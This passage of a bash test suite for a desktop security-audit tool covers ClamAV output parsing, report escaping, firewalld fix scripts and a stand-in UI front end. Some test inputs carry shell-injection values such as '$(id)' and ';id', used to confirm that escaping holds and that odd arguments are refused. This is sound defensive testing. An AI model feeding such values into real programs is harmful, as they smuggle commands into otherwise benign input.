         && "$(_clamav_before_summary "a${mark}b${mark}c")" == "a${mark}b" && "$(_clamav_before_summary $'a\nb')" == $'a\nb' && $(( SECONDS - t0 )) -lt 20 ]] && echo "deep-scan-flood-in-one-pass"
      # Nor does text after a summary (a file name can hold that line).
      printf '#!/bin/bash\nprintf "x: Evil FOUND\\n\\n----------- SCAN SUMMARY -----------\\nInfected files: 1\\nScanned files: 7\\n"; head -c 2000000 /dev/zero | tr "\\0" x | fold -w 80\nexit 1\n' > "$DW/bin/clamscan"
      _CLAMAV_SCAN_LIMIT=60; t0=$SECONDS; dw_run check_deep_malware
      [[ $(( SECONDS - t0 )) -lt 25 && "${F_TITLE[*]:-}" == *"ClamAV found 1 infected"* && "$(_clamav_scan_counts "$(clamscan)")" == "7 0 1" ]] && echo "deep-scan-flood-after-summary" )
) > "$W/deepwalk.out" 2>&1
for m in deep-suid-in-private-folder-kept deep-private-folders-not-writable-by-all deep-one-walk-for-both-checks \
 deep-no-unexpected-failures deep-snapshots-left-out deep-beside-a-private-folder deep-check-again-walks-again deep-group-folder-is-not-private deep-true-total-root-first deep-expected-keys-kept \
 deep-unlisted-change-counts-again deep-stopped-walk-not-passed deep-half-walk-says-so deep-read-errors-told-apart \
 deep-no-answer-not-passed deep-network-mounts-left-out autostart-suspicious-found autostart-normal-not-flagged \
 autostart-system-cron-read autostart-padding-is-suspicious autostart-hidden-only-in-its-group \
 autostart-reads-once-no-special-files deep-xdg-user-dir-limited deep-scan-stopped-by-force deep-scan-output-not-held deep-scan-flood-in-one-pass deep-scan-flood-after-summary; do
    expect "$W/deepwalk.out" "$m" "$m"
done
# The report and the dashboard's input, drawn without a process for every
# short text: the same escaping, few processes, and no second writing of a
# report that is still right.
(
    # shellcheck source=../bazzite-sec-audit.sh
    source "$TOOL"
    exec 2> "$W/rep.err"
    QUIET=1; STATE_DIR="$W/rep-state"; RUN_ID=rep; RUN_LOG="$W/rep.log"; UI_MODE=none; DESKTOP_USER=""; REPORT_DIR=""
    mkdir -p "$STATE_DIR"
    # What the helpers make of odd text, against other implementations of
    # the same rules (for the line wraps: the awk program they came from).
    texts=("" plain $'end\n' $'end\n\n\n' $'\n' $'\n\nlead' '<b>&amp;"x"</b>' "it's \\ b\\\\s \\n" $'ctl \e[2J\a\x01\x7f\v\f\b end'
           $'tab\tand\rcr\r\n' 'héllo • “ünï” 日本 🎮' $'c1 \xc2\x9b31m \xc2\x85x' $'bad \xff utf \xe6<b\xf0&\xe6' $'\xe6\\' $'q\xe6\n\n' '`c` ```f``` ![i](u) [a]: b' '-n' '%s $(id) `id` * ? [a-z]'
           $'list:\n- one <1>\n- two\n  indented\n• b\n12. num\ntail\n\npara\n \t- tabbed\nx\ny' $'a:\nb\n٣. c\nd\n\n')
    reflow_awk() {
        _html "$1" | awk '
            { line = $0
              if (NR == 1) { out = line; prev = line; next }
              if (line == "" || prev == "" || line ~ /^[ \t]*(- |• |[0-9]+\. )/ || prev ~ /^[ \t]*(- |• |[0-9]+\. )/ \
                  || prev ~ /:$/ || line ~ /^ {2,}/) out = out "<br>" line
              else out = out " " line
              prev = line }
            END { printf "%s", out }'
    }
    escaped() {
        local t same=1
        for t in "${texts[@]}"; do
            printf '%s\0%s\0%s\0' "$t" "$(_html "$t.")" "$(_json_str "$t")"
            [[ "$(_reflow_html "$t")" == "$(reflow_awk "$t")" ]] || same=0
            # The twins that set REPLY give what $(...) gives.
            _html_v "$t"; [[ "$REPLY" == "$(_html "$t")" ]] || same=0
            _md_v "$t"; [[ "$REPLY" == "$(_md "$t")" ]] || same=0
        done > "$W/rep-texts"
        (( same )) && python3 -I -c '
import json, sys
f = open(sys.argv[1], "rb").read().split(b"\0")[:-1]
for t, h, j in zip(f[::3], f[1::3], f[2::3]):
    assert h == t.replace(b"&", b"&amp;").replace(b"<", b"&lt;").replace(b">", b"&gt;").replace(b"\"", b"&quot;") + b".", (t, h)
    keep = bytes(c for c in t if c >= 32 and c != 127 or c in b"\t\r\n")
    assert json.loads(j.decode("latin-1")).encode("latin-1") == keep, (t, j)
assert len(f) == 3 * int(sys.argv[2])' "$W/rep-texts" "${#texts[@]}"
    }
    LC_ALL=C.UTF-8 escaped && LC_ALL=C escaped && echo "report-escaping-same-rules"

    _load_check_table
    for e in "${STANDARD_CHECKS[@]}"; do CHECK_ORDER+=("${e%%|*}"); CHECK_STATUS["${e%%|*}"]=fail; done
    for k in "${!FEATURE_NAME[@]}"; do _FEATURE_SEEN["$k"]=out; done
    _FEATURE_SEEN["ssh"]=$'in\tkeys <k>'; _FEATURE_SEEN["docker"]=$'unknown\tmay be'
    evil=$'T <i>&"q\\ \e[1m`x` ü'
    sev=(info low medium high)
    for n in {0..23}; do
        CURRENT_CHECK="${CHECK_ORDER[n % ${#CHECK_ORDER[@]}]}"
        finding "${sev[n % 4]}" "${evil} $n" $'one\ntwo <x>\n' $'by <hand>\n```\n\n' fix_sysctl a
        finding_change "now <$n>" "after & $n" "$W_REBOOT" 'odd <tag>|text "q"'
        finding_affects "docker?|asks <d>" "ssh!|stops <s>" "sharing|changes"
    done
    unset 'F_SEV[4]' 'F_CHECK[4]' 'F_TITLE[4]' 'F_STATE[4]'   # a gap in the numbers
    F_STATE[1]=expected; F_EXP_DATE[1]=2026-01-02; F_EXP_ITEMS[1]='a%2Cb,c<d'
    F_STATE[2]=fixed; F_VERIFY[2]=verified; F_STATE[3]=fixed; F_VERIFY[3]=still; F_VERIFY[6]=gone
    F_DETAIL[7]=$(seq -f 'line %g <l>' 1 30)
    # Everything a finding says arrives, once and escaped, most severe first.
    a=$(echo "$BASHPID")
    _write_markdown > "$W/rep.md"; _write_html > "$W/rep.html"; _review_input > "$W/rep.json"; _dashboard_input 3 > "$W/rep-dash.json"
    b=$(echo "$BASHPID")
    python3 -I - "$W" << 'PY' && echo "report-findings-complete-escaped"
import json, re, sys
w = sys.argv[1]
md, page, review, dash = (open(w + "/" + n, encoding="utf-8").read() for n in ("rep.md", "rep.html", "rep.json", "rep-dash.json"))
review, dash = json.loads(review), json.loads(dash)
sev = ["info", "low", "medium", "high"]
left = [n for n in range(24) if n != 4]
rank = lambda n: (-(n % 4), n)
gone, expected = [2, 6], 1
cards = [int(x) for x in re.findall(r'<div class="f [a-z ]*" id="f(\d+)">', page)]
group = lambda n: 4 if n in gone else 2 if n == expected else {3: 0, 2: 0, 1: 1, 0: 3}[n % 4]
assert cards == sorted(left, key=lambda n: (group(n), rank(n))), cards
title = 'T &lt;i&gt;&amp;&quot;q\\ \x1b[1m`x` ü %d'
for n in left:
    assert page.count("<h3>" + title % n + "</h3>") == 1, n
    assert "<td>now &lt;%d&gt;</td>" % n in page and "<td>after &amp; %d</td>" % n in page, n
    assert ("T \\<i>&\"q\\\\ \x1b[1m\\`x\\` ü %d" % n) in md, n
assert [int(x) for x in re.findall(r"(?m)^### \[\w+\] .* ü (\d+)$", md)] == sorted((n for n in left if n != expected), key=rank), "the order in the Markdown report"
assert "<i>" not in page and "<tag>" not in page and "<x>" not in page and "<l>" not in page
assert "SSH logins to this PC - stops it (in use here: keys &lt;k&gt;): stops &lt;s&gt;</li>" in page
assert page.index("SSH logins to this PC - stops") < page.index("Docker - you choose") < page.index("not set up on this PC): changes")
assert page.count("Show the other 24 lines") == 1 and "Expected: a,b, c\\<d)" in md
assert "\n````\nby <hand>\n```\n\n\n````\n" in md
f = review["findings"]
shown = [n for n in left if n % 4 and n not in gone + [3]]   # 3: its fix was applied
assert [int(x["id"]) for x in f] == sorted((n for n in shown if n != expected), key=rank) + [n for n in shown if n == expected], [x["id"] for x in f]
for x in f:
    n = int(x["id"])
    assert x["title"] == 'T <i>&"q\\ [1m`x` ü %d' % n and x["sev"] == sev[n % 4] and x["now"] == "now <%d>" % n
    assert x["manual"] == "by <hand>\n```" and [a["mark"] for a in x["affects"]] == ["!", "?", "-"] and x["affects"][0]["stops"] is True
    assert [a["tag"] for a in x["warnings"]] == ["needs a reboot", "odd <tag>"] and x["expected"] is (n == expected)
assert len(dash["checks"]) >= 20 and dash["open"] == {"high": 6, "medium": 4, "low": 5, "info": 5}, dash["open"]
PY
    # One process per finding and page is fine, one per word is not. (It was
    # over 5000, and is about 500. The numbers of new processes go up by one.)
    (( b - a < 1200 )) && echo "report-drawn-with-few-processes" || echo "processes: $((b - a))"

    # write_reports writes again only when the report would say something else.
    eval "$(declare -f _write_html | sed '1s/_write_html/_real_write_html/')"
    _write_html() { echo written >> "$W/rep-count"; _real_write_html; }
    wrote() { : > "$W/rep-count"; write_reports > /dev/null; [[ "$(grep -c . "$W/rep-count")" == "$1" ]] || { echo "not $1 writes: $2"; all=0; }; }
    DESKTOP_USER="$U"; REPORT_DIR="$UH/rep-reports"; all=1
    wrote 1 first; wrote 0 unchanged
    [[ "$REPORT_HTML" == "$REPORT_DIR/"* && "$(stat -c %U:%a "$REPORT_HTML")" == "$U:600" ]] || { echo "not the user's copy: $REPORT_HTML"; all=0; }
    (( all )) && echo "report-not-rewritten-unchanged"
    all=1
    F_STATE[7]=fixed; F_VERIFY[7]=reboot;            wrote 1 "a fix"; wrote 0 "after a fix"
    NEEDS_REBOOT=1; REBOOT_REASONS+=("kernel <a>");  wrote 1 "a reboot note"
    REBOOT_REASONS+=("another");                     wrote 1 "a second reboot note"
    F_FIXNOTE[7]="Delete it by hand.";               wrote 1 "a fix's note"
    SCORE_NOW=77;                                    wrote 1 "the score"
    hostname() { echo new-name; };                   wrote 1 "the PC's name"; unset -f hostname; wrote 1 "and back"
    F_STATE[7]=open; F_VERIFY[7]=undone;             wrote 1 "an undo"
    F_STATE[11]=expected;                            wrote 1 "an Expected mark"
    F_STATE[11]=open; F_EXP_NOTE[11]="It got worse"; wrote 1 "an Expected mark that no longer counts"
    CHECK_NOTE["check_sudo"]="seen";                 wrote 1 "a check's note"
    mkdir -p "$(_undo_dir)"; : > "$(_undo_dir)/undo-all.sh"; wrote 1 "the first undo step"
    grep -q 'undo-all.sh' "$REPORT_MD" && grep -q 'kernel &lt;a&gt;; another' "$REPORT_HTML" || { echo "stale report"; all=0; }
    wrote 0 "nothing after all that"
    (( all )) && echo "report-rewritten-after-every-change"
    all=1
    rm -f "$REPORT_HTML";                            wrote 1 "the page was deleted"; [[ -s "$REPORT_HTML" ]] || all=0
    rm -f "$REPORT_MD";                              wrote 1 "the text was deleted"; [[ -s "$REPORT_MD" ]] || all=0
    : > "$REPORT_HTML";                              wrote 1 "the page was emptied"; [[ -s "$REPORT_HTML" ]] || all=0
    rm -f "$STATE_DIR/reports/"*.md;                 wrote 1 "root's copy was deleted"
    REPORT_DIR="$UH/rep-other";                      wrote 1 "another folder"; [[ -s "$REPORT_DIR/${REPORT_HTML##*/}" && "$REPORT_HTML" == "$REPORT_DIR/"* ]] || all=0
    wrote 0 "the same folder"
    (( all )) && echo "report-rewritten-when-missing"
    all=1
    # Not written everywhere: tried again each time, until it worked.
    mkdir "$W/rep-locked"; chmod 700 "$W/rep-locked"
    REPORT_DIR="$W/rep-locked/r";                    wrote 1 "a folder the user cannot write"; wrote 1 "still not"
    [[ "$REPORT_HTML" == "$STATE_DIR/"* && $REPORT_FALLBACK -eq 1 ]] || all=0
    chmod 777 "$W/rep-locked";                       wrote 1 "it can be written now"; [[ -s "$REPORT_DIR/${REPORT_HTML##*/}" && $REPORT_FALLBACK -eq 0 ]] || all=0
    wrote 0 "and it was"
    RUN_ID=rep2; mkdir -p "$STATE_DIR/reports/bazzite-security-rep2.html"; wrote 1 "root's copy cannot be written"
    rmdir "$STATE_DIR/reports/bazzite-security-rep2.html"; wrote 1 "after a first write that failed"
    [[ -s "$REPORT_HTML" ]] && cmp -s "$REPORT_HTML" "$STATE_DIR/reports/bazzite-security-rep2.html" || all=0
    wrote 0 "and it worked"
    # A full disk (root's copy alone: /dev/full has no end to copy).
    RUN_ID=rep3; DESKTOP_USER=""; ln -s /dev/full "$STATE_DIR/reports/bazzite-security-rep3.md"; wrote 1 "the disk is full"
    [[ -z "$_REPORT_SAVED" ]] || { echo "a cut report counts as saved"; all=0; }
    # One that broke off half way does not count as saved either.
    RUN_ID=rep4; keep=$(declare -f _write_html); _write_html() { echo half; return 1; }
    write_reports; [[ -z "$_REPORT_SAVED" ]] || { echo "a report that broke off counts as saved"; all=0; }
    eval "$keep"; write_reports; [[ -n "$_REPORT_SAVED" ]] || { echo "the whole one does not"; all=0; }
    (( all )) && echo "report-write-failure-tried-again"

    # What of a check was not checked is said once: before it, or by the
    # result "Skipped".
    ( a="${CHECK_ORDER[0]}"; b="${CHECK_ORDER[1]}"; CHECK_NOTE=(); CHECK_NA=(); CHECK_STATUS["$a"]=fail; CHECK_STATUS["$b"]=skipped
      CHECK_SKIPPED=(["$a"]="file <a>" ["$b"]="file <b>"); md=$(_write_markdown); page=$(_write_html)
      [[ "$md" == *"| ${CHECK_TITLE[$a]} | Findings | Not checked: file \\<a> |"* && "$md" == *"| ${CHECK_TITLE[$b]} | Skipped | file \\<b> |"* \
         && "$page" == *"<td>Not checked: file &lt;a&gt;</td>"* && "$page" == *"<td>file &lt;b&gt;</td>"* ]] && echo "report-says-what-was-not-checked" )

    # A variable the report starts to read must be added to _REPORT_VARS.
    unset -f _write_html; eval "$(declare -f _real_write_html | sed '1s/_real_write_html/_write_html/')"
    python3 -I - "${_REPORT_VARS[*]}" "$(compgen -v)" 3< <(declare -f) << 'PY' && echo "report-vars-complete"
import os, re, sys
listed, known = set(sys.argv[1].split()), set(sys.argv[2].split())
body = dict(re.findall(r"^(\w+) \(\) *\n(.*?)^\}$", os.fdopen(3, encoding="utf-8", errors="replace").read(), re.M | re.S))
# Not what the report shows: caches and what helpers work with; how use of a
# feature is found out (feature_status keeps the answer in _FEATURE_SEEN).
other = {"REPLY", "IFS", "LC_ALL", "BASH_REMATCH", "_CF", "_CF_READY", "FEATURE_NAME"}
seen, todo, used = {"feature_status"}, ["_write_markdown", "_write_html"], set()
while todo:
    f = todo.pop()
    if f in seen: continue
    seen.add(f)
    words = set(re.findall(r"\w+", body[f]))
    todo += [w for w in words if w in body and "_" in w]   # (not "log" or "main" in a text)
    used |= {w for w in words & known if re.fullmatch(r"_?[A-Z][A-Z0-9_]*", w)}
used |= {"_FEATURE_SEEN"}
if len(seen) < 25 or used - listed - other:
    sys.exit("missing in _REPORT_VARS: %s (%d functions)" % (sorted(used - listed - other), len(seen)))
PY
) > "$W/rep.out"
cat "$W/rep.out" >> "$W/rep.err"
for m in report-escaping-same-rules report-findings-complete-escaped report-drawn-with-few-processes report-not-rewritten-unchanged \
         report-rewritten-after-every-change report-rewritten-when-missing report-write-failure-tried-again report-says-what-was-not-checked report-vars-complete; do
    if grep -qxF "$m" "$W/rep.out"; then ok "$m"; else bad "$m ($(grep -v '^report-' "$W/rep.err" | tail -n 5 | tr '\n' ' '))"; fi
done
# The bsc-block fix scripts (plan section 2): the text only, nothing runs.
# fix_close_ports offers them (see section 6); tests/fw/test_fwfix.py runs
# the scripts with stand-ins, the firewall harness against a real firewalld.
(
    # shellcheck source=../lib/common.sh
    source "$HERE/../lib/common.sh"
    # shellcheck source=../checks/network.sh
    source "$HERE/../checks/network.sh"
    SCRIPT_DIR=/opt/bsc-t6; RUN_TMP=/run/bsc-t6
    bk='rule priority="-2" family="ipv4" source address="192.168.1.20" port port="3000" protocol="tcp" accept'
    brk=$(_bsc_reject_rule 3000/tcp keep)
    br40=$(_bsc_reject_rule 40000/udp)
    brec=/var/lib/bsc-t6/backups/t6/f1/bsc-block.added
    bs=$(_bsc_block_script "$brec" '1:tcp:*:3000,2:udp:*:40000' enp5s0 3000/tcp,40000/udp '' "$bk" "$brk" "$br40")
    bu=$(_bsc_undo_script "$brec" "$bk" "$brk" "$br40")
    [[ "$brk" == 'rule priority="-1" port port="3000" protocol="tcp" reject' \
       && "$br40" == 'rule port port="40000" protocol="udp" reject' ]] && echo "bsc-reject-rules"
    [[ "$bs" == *$'\n    _fwr gate create || exit 1\n'* && "$bs" == *"--permanent --new-policy=bsc-block"* \
       && "$bs" == *"--set-priority=-32768"* && "$bs" == *"--set-target=CONTINUE"* \
       && "$bs" == *"--add-ingress-zone=ANY"* && "$bs" == *"--add-egress-zone=HOST"* ]] && echo "bsc-create-branch"
    [[ "$bs" == *$'\n    _fwr gate use || exit 1\n'* \
       && "$bs" == *"_fcq --policy=bsc-block --query-rich-rule=$(_q "$br40") || { _bsc_t3=1; echo t3 >> \"\$_bsc_rec\"; _fc --policy=bsc-block --add-rich-rule=$(_q "$br40"); }"* \
       && "$bs" == *"_fcq --permanent --policy=bsc-block --query-rich-rule=$(_q "$br40") || { _bsc_p3=1; echo p3 >> \"\$_bsc_rec\"; _fc --permanent --policy=bsc-block --add-rich-rule=$(_q "$br40"); }"* ]] \
        && echo "bsc-use-branch"
    bka="--permanent --policy=bsc-block --add-rich-rule=$(_q "$bk")"
    bra="--permanent --policy=bsc-block --add-rich-rule=$(_q "$brk")"
    # In each branch (use, then create): the copy of the kept device first.
    buse=${bs%%$'\nelse\n'*} bnew=${bs#*$'\nelse\n'}
    [[ "$buse" == *"$bka"*"$bra"* && "$buse" != *"$bra"*"$bka"* \
       && "$bnew" == *"$bka"*"$bra"* && "$bnew" != *"$bra"*"$bka"* ]] && echo "bsc-keeper-before-reject"
    [[ "$bs" == *"_fwr verify --listeners 1:tcp:\\*:3000\\,2:udp:\\*:40000 --lan enp5s0 --closed 3000/tcp\\,40000/udp --before \"\$_bsc_before\" --policy bsc-block || "* ]] \
        && echo "bsc-two-ports-verified"
    # --reload only once, in the create branch, after gate create and bindings save.
    bn=0 bseen=""
    while IFS= read -r bl; do
        case "$bl" in
            else) bseen+=e ;;
            *"_fwr gate create"*) bseen+=g ;;
            *"_fwr bindings save"*) bseen+=s ;;
            *--reload*) bn=$((bn + 1)); bseen+=r ;;
            fi) bseen+=f ;;
        esac
    done <<< "$bs"
    [[ $bn -eq 1 && "$bseen" == egsrf ]] && echo "bsc-reload-only-when-created"
    [[ "$bu" != *fwreach* && "$bu" != *--reload* && "$bu" == *"_fc --permanent --delete-policy=bsc-block"* \
       && "$bu" == *"--remove-rich-rule=$(_q "$br40")"*"--remove-rich-rule=$(_q "$bk")"* ]] && echo "bsc-undo-firewall-cmd-only"
    # The undo takes out only what the block recorded it added itself.
    [[ "$bs" == *"_bsc_rec=${brec}"* && "$bu" == *"_bsc_rec=${brec}"* \
       && "$bu" == *"if _bsc_added p3; then _fc --permanent --policy=bsc-block --remove-rich-rule=$(_q "$br40") || true; fi"* \
       && "$bu" == *"if _bsc_added t1; then _bsc_gone "* ]] \
        && ! _bsc_undo_script bsc-block.added "$bk" "$brk" > /dev/null \
        && ! _bsc_block_script /a/../b '1:tcp:*:3000' enp5s0 3000/tcp '' "$brk" > /dev/null && echo "bsc-undo-only-what-was-added"
    # Every call of the helper is python3 -I: in the script, and in checks/ and lib/.
    bi=1
    while IFS= read -r bl; do
        [[ "$bl" != *fwreach.py* || "$bl" == *"python3 -I "* ]] || bi=0
    done <<< "$bs"
    while IFS= read -r bl; do
        [[ "$bl" != *python3* || "$bl" == *"python3 -I"* ]] || bi=0
    done < <(cat "$HERE"/../checks/*.sh "$HERE"/../lib/*.sh | grep -F fwreach)
    [[ $bi -eq 1 && "$bs" == *"python3 -I /opt/bsc-t6/lib/fwreach.py"* ]] && echo "bsc-helper-python-I"
    # Nothing reads firewalld's text output any more (lib/fwreach.py asks
    # over D-Bus): no zone, service or ipset text is parsed in checks/ or
    # lib/. Manual steps may still name --list-all for the person to run.
    ! grep -qE -- '(\$\(|<\()[^#]*firewall-cmd[^#]*(--list-all|--info-ipset|--get-active-zones|--info-service|--get-zone-of)|_fw_rule_split|_FW_ZONE_ALL|_listener_reach' \
        "$HERE"/../checks/*.sh "$HERE"/../lib/*.sh && echo "no-firewalld-text-parsing"
    # The strict rule form: quotes, "$", backslashes, line breaks, no
    # protocol, priority 0, a network as the kept device: refused.
    bok=1
    for br in 'rule port port="3000" protocol="tcp" reject"' 'rule port port="3$00" protocol="tcp" reject' \
              'rule port port="30\00" protocol="tcp" reject' $'rule port port="3000" protocol="tcp" reject\n' \
              $'rule port port="3000" protocol="tcp" reject\nrule port port="22" protocol="tcp" accept' \
              'rule port port="3000" reject' 'rule priority="0" port port="3000" protocol="tcp" reject' \
              'rule priority="-2" family="ipv4" source address="192.168.1.0/24" port port="3000" protocol="tcp" accept' \
              'rule priority="-1" family="ipv4" source address="192.168.1.20" port port="3000" protocol="tcp" accept'; do
        _bsc_rule_ok "$br" && bok=0
    done
    _bsc_rule_ok "$bk" && _bsc_rule_ok "$brk" && _bsc_rule_ok "$br40" || bok=0
    [[ $bok -eq 1 ]] && echo "bsc-rule-form-strict"
    # A device kept needs the reject after it (priority -1), not at 0: the
    # same call with the -1 reject is written, so only the priority refuses.
    _bsc_block_script "$brec" '1:tcp:*:3000' enp5s0 3000/tcp '' "$bk" "$brk" > /dev/null \
        && ! _bsc_block_script "$brec" '1:tcp:*:3000' enp5s0 3000/tcp '' "$bk" 'rule port port="3000" protocol="tcp" reject' > /dev/null \
        && echo "bsc-keeper-needs-reject-at-1"
    # Narrowing a zone in place (plan 2.7, 2.8): each change now and in the
    # saved settings, only when needed, the wide range out before a port is
    # added; no reload; the undo is firewall-cmd only, what was added out
    # first.
    zs=$(_zone_narrow_script '1:tcp:*:22' enp5s0 FedoraWorkstation 'port:1025-65535/tcp' 'service:mdns,port:5000/tcp' '')
    zu=$(_zone_narrow_undo FedoraWorkstation 'port:1025-65535/tcp' 'service:mdns,port:5000/tcp' '')
    [[ "$zs" == *"_fcq --zone=FedoraWorkstation --query-port=1025-65535/tcp && { _fz_c1=1; _fc --zone=FedoraWorkstation --remove-port=1025-65535/tcp; }"* \
       && "$zs" == *"_fcq --permanent --zone=FedoraWorkstation --query-service=mdns || { _fz_c4=1; _fc --permanent --zone=FedoraWorkstation --add-service=mdns; }"*"--add-port=5000/tcp; }"* \
       && "$zs" == *"_fwr gate narrow --zone FedoraWorkstation --remove port:1025-65535/tcp --add service:mdns\,port:5000/tcp || exit 1"* \
       && "$zs" == *"_fwr verify --listeners 1:tcp:\\*:22 --lan enp5s0 --before \"\$_fz_before\" --zone FedoraWorkstation"* \
       && "$zs" != *--reload* && "$zu" != *--reload* && "$zu" != *fwreach* \
       && "$zu" == *"_fc --zone=FedoraWorkstation --remove-port=5000/tcp || true"*"_fc --permanent --zone=FedoraWorkstation --add-port=1025-65535/tcp || true"* ]] \
        && echo "zone-narrow-now-and-saved-no-reload"
    # Its undo checks each entry after its step and fails plainly.
    [[ "$zu" == *"_fz_is 1 $(_q "zone FedoraWorkstation (the running firewall)") port:5000/tcp --zone=FedoraWorkstation --query-port=5000/tcp"* \
       && "$zu" == *"_fz_is 0 $(_q "zone FedoraWorkstation (the saved settings)") port:1025-65535/tcp --permanent --zone=FedoraWorkstation --query-port=1025-65535/tcp"* \
       && "$zu" == *"$(_q "The undo did not finish")"* ]] && echo "zone-undo-checks-each-entry"
    # The same call with a plain zone and entry is written, so each refusal
    # is for the odd zone name or the odd entry alone.
    _zone_narrow_script '1:tcp:*:22' enp5s0 FedoraWorkstation 'port:1025-65535/tcp' '' '' > /dev/null \
        && ! _zone_narrow_script '1:tcp:*:22' enp5s0 'odd zone' 'port:1025-65535/tcp' '' '' > /dev/null \
        && ! _zone_narrow_script '1:tcp:*:22' enp5s0 FedoraWorkstation 'port:1025-65535/tcp;id' '' '' > /dev/null \
        && echo "zone-narrow-refuses-odd-arguments"
) > "$W/t6bsc.out" 2>&1
for m in no-firewalld-text-parsing bsc-reject-rules bsc-create-branch bsc-use-branch bsc-keeper-before-reject bsc-two-ports-verified \
         bsc-reload-only-when-created bsc-undo-firewall-cmd-only bsc-helper-python-I bsc-rule-form-strict \
         bsc-keeper-needs-reject-at-1 zone-narrow-now-and-saved-no-reload zone-narrow-refuses-odd-arguments \
         bsc-undo-only-what-was-added zone-undo-checks-each-entry; do
    expect "$W/t6bsc.out" "$m" "$m"
done
# --install and the other actions that change the PC only after a "yes"
# say so and stop when nobody can answer (no terminal, no desktop).
mkdir -p "$W/unatt-state"; chmod 700 "$W/unatt-state"
unatt_ok=1
for a in --install --install-timer --uninstall --remove-timer --undo --update; do
    out=$(env -u DISPLAY -u WAYLAND_DISPLAY AUDIT_STATE_DIR="$W/unatt-state" setsid bash "$TOOL" "$a" --no-gui < /dev/null 2>&1); rc=$?
    [[ $rc -eq 1 && "$out" == *"${a} asks before it changes anything"*"nothing was changed."* ]] || { unatt_ok=0; echo "  $a: rc=$rc ${out: -160}"; }
done
[[ $unatt_ok -eq 1 && ! -e "/usr/local/share/applications/bazzite-security-check.desktop" ]] && ok "unattended-changes-refused" || bad "unattended-changes-refused"

# One window for the whole run: ui_app talks to one long-lived front end
# over two pipes. A stand-in that speaks the same protocol (no Qt here)
# shows that it is one process for every page, that it works from $(...),
# and that a front end that fails or goes away means "use kdialog" (3), not
# a hang and not "cancelled".
cat > "$W/fake-front.py" <<'PYEOF'
import json, os, signal, subprocess, sys, time
log = open(sys.argv[1], "a")
def note(*a):
    print(*a, file=log, flush=True)
def send(rid, status, answer):
    sys.stdout.write('{"id":%s,"status":%d,"answer":%s}\n' % (json.dumps(rid), status, json.dumps(answer)))
    sys.stdout.flush()
if sys.argv[2] != "serve":
    note("oneshot", sys.argv[2])
    print(json.dumps({"oneshot": sys.argv[2]}))
    sys.exit(0)
n = 0
note("pid", os.getpid())
for line in sys.stdin:
    m = json.loads(line)
    if m.get("hang") or m.get("data", {}).get("hang"):
        # Stuck: deaf to "quit", to the end of its input and to SIGTERM.
        signal.signal(signal.SIGTERM, signal.SIG_IGN)
        note("hanging")
        while True:
            time.sleep(1000)
    if m.get("deaf"):
        # Deaf to "quit" and to the end of its input, but not to SIGTERM.
        note("deaf")
        while True:
            time.sleep(1000)
    if m.get("freeze"):
        # Stopped (as by SIGSTOP from outside): it reads nothing any more.
        note("frozen")
        os.kill(os.getpid(), signal.SIGSTOP)
    if m.get("quit"):
        note("quit")
        break
    if m.get("leave"):
        sys.exit(7)             # it ends while nobody waits for an answer
    if "mode" not in m:
        note(json.dumps(m, sort_keys=True))
        continue
    n += 1
    d = m["data"]
    if d.get("die"):
        sys.exit(7)
    if d.get("chatty"):
        # It ends, and leaves a program behind that holds its stderr and
        # keeps writing to it.
        p = subprocess.Popen(["bash", "-c", "while echo chatter >&2; do sleep 0.2; done"],
                             stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL)
        note("child", p.pid)
        os._exit(0)
    if d.get("holder"):
        # It ends, and leaves a program behind that holds its answer pipe.
        p = subprocess.Popen(["sleep", "300"], stdin=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        note("child", p.pid)
        os._exit(0)
    if d.get("fds"):
        # What this process has open: {descriptor: what it is}.
        fds = {}
        for fd in os.listdir("/proc/self/fd"):
            try:
                fds[fd] = os.readlink("/proc/self/fd/" + fd)
            except OSError:
                pass
        send(m["id"], 0, fds)
        continue
    try:
        if d.get("stderr"):
            sys.stderr.write(d["stderr"])
        for _ in range(d.get("flood", 0) // 100):
            sys.stderr.write("f" * 99 + "\n")
        sys.stderr.flush()
    except OSError:
        pass                    # the other side stopped reading
    if d.get("long"):
        sys.stdout.write("x" * d["long"])
        sys.stdout.flush()
        continue
    if d.get("line"):
        # A line whose first d["line"] bytes have the form of an answer:
        # "fill" in the answer, then d["more"] bytes, then the line end.
        head = '{"id":%s,"status":0,"answer":"' % json.dumps(m["id"])
        fill = d.get("fill", "x").encode()
        body = fill * ((d["line"] - len(head) - 2) // len(fill))
        body += b"x" * (d["line"] - len(head) - 2 - len(body))
        sys.stdout.buffer.write(head.encode() + body + b'"}' + b"y" * d.get("more", 0) + b"\n")
        sys.stdout.flush()
        continue
    if d.get("noid"):
        # "That request could not be read", and an answer to it all the same.
        send("", 3, None)
    if d.get("stale"):
        send("an-earlier-request", 0, {"wrong": True})
    if d.get("garbage"):
        sys.stdout.write("not an answer\n")
        sys.stdout.flush()
    elif d.get("fail"):
        send(m["id"], 3, None)
    elif d.get("cancel"):
        send(m["id"], 1, None)
    elif "status" in d:
        send(m["id"], d["status"], {"status": d["status"]})
    else:
        send(m["id"], 0, {"mode": m["mode"], "say": d.get("say"), "n": n})
PYEOF
(
    # shellcheck disable=SC1090
    source "$TOOL"
    RUN_LOG="$W/front-run.log"; : > "$RUN_LOG"
    FL="$W/front.log"
    _ui_app_cmd() { python3 -I "$W/fake-front.py" "$FL" "$@"; }
    ui_theme_prepare() { :; }
    new_run() { ui_front_stop; RUN_TMP=$(mktemp -d "$W/front-rt.XXXXXX"); UI_MODE=kde; _QML_OK=yes; : > "$FL"; }

    new_run; ui_front_start
    # (Its two pipes have no name any more; what is in the private folder
    # is the note of its processes.)
    [[ -n "$_UI_FRONT_W" && "$(ls -A "$RUN_TMP")" == ui-front-seen ]] && echo "front-started"
    a=$(ui_app wizard '{"say":"one"}'); rc=$?
    [[ $rc -eq 0 && "$a" == '{"mode": "wizard", "say": "one", "n": 1}' ]] && echo "front-answer-in-subshell"
    a=$(ui_app dialog '{"say":"two } \"x\""}'); rc=$?
    ui_app check '{"say":"three"}' > "$W/front-a3"
    [[ $rc -eq 0 && "$a" == *'"n": 2}' && "$(cat "$W/front-a3")" == *'"n": 3}' ]] && ! grep -q oneshot "$FL" && echo "front-one-process"
    a=$(ui_app confirm '{"cancel":true}'); rc=$?
    [[ $rc -eq 1 && -z "$a" ]] && echo "front-cancelled-is-1"
    a=$(ui_app confirm '{"stale":true,"say":"s"}'); rc=$?
    [[ $rc -eq 0 && "$a" == *'"say": "s"'* ]] && echo "front-stale-answer-skipped"
    a=$(ui_app dashboard "$(python3 -I -c 'import json; print(json.dumps({"say": "x" * 60000}))')"); rc=$?
